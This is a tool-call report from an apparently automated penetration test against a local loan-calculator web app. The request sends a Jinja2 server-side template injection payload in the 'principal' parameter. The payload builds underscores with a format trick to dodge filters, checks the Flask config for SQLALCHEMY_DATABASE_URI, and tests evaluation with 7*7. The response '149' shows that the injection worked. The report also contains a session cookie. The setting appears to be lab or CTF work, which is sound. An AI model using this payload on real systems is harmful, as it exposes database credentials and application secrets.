# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-19
- **Identifier**: test_uri_key_sqlalchemy_databa
- **Call ID**: 3JDXyzjohThlZI0kVUABCMxoHz8

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
headers: 'Cookie: session=eyJ1c2VyX2lkIjoxfQ.aqS8ow.MFKenfJosUgCMZ62e8aVhlBEWAI'
https: auto
keyword: loan_principal
method: GET
query-params: principal={%set u='%c'%95%}{%for k in config%}{%if k == 'SQLALCHEMY' ~ u ~ 'DATABASE' ~ u ~ 'URI'%}{%print(1)%}{%endif%}{%endfor%}{%print(7*7)%}&payment=212.47&term=60
redirect-times: 0
show-request: "no"
timeout: 10
url: http://127.0.0.1:32848/total_loan_payments
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (GET http://127.0.0.1:32848/total_loan_payments)
[info] request packet (520 bytes):
GET /total_loan_payments?principal=%7B%25set+u%3D%27%25c%27%2595%25%7D%7B%25for+k+in+config%25%7D%7B%25if+k+%3D%3D+%27SQLALCHEMY%27+~+u+~+%27DATABASE%27+~+u+~+%27URI%27%25%7D%7B%25print%281%29%25%7D%7B%25endif%25%7D%7B%25endfor%25%7D%7B%25print%287%2A7%29%25%7D&payment=212.47&term=60 HTTP/1.1
Host: 127.0.0.1:32848
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Cookie: session=eyJ1c2VyX2lkIjoxfQ.aqS8ow.MFKenfJosUgCMZ62e8aVhlBEWAI


[info] remote 127.0.0.1:32848 is open
[info] dns: 117ns, connect: 367.133µs, server: 11.706337ms, total: 12.613053ms
[info] response: HTTP/1.1 200 OK (body size: 134)
[info] response packet [size:377] saved to /home/djx/yakit-projects/temp/http-response-1586402602.txt
[info] response packet (377 bytes):
HTTP/1.1 200 OK
Date: Fri, 04 Dec 2026 07:07:50 GMT
Server: Apache/2.4.67 (Debian)
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Vary: Cookie,Accept-Encoding
Content-Type: text/html; charset=utf-8
Content-Length: 134


        { "loan_principal": "149" ,"monthly_payment": "212.47", "loan_term_amount": "60", "total_loan_payments": "12748.2" }
        
[info] searching keyword pattern: loan_principal
[info] keyword match:
   9 | Content-Length: 134
  10 | 
  11 | 
  12 >         { "loan_principal": "149" ,"monthly_payment": "212.47", "loan_term_amount": "60", "total_loan_payments": "12748.2" }
                   ^~~~~~~~~~~~~~~                                                                                                 
  13 |         

``````````

## STDERR

(empty)
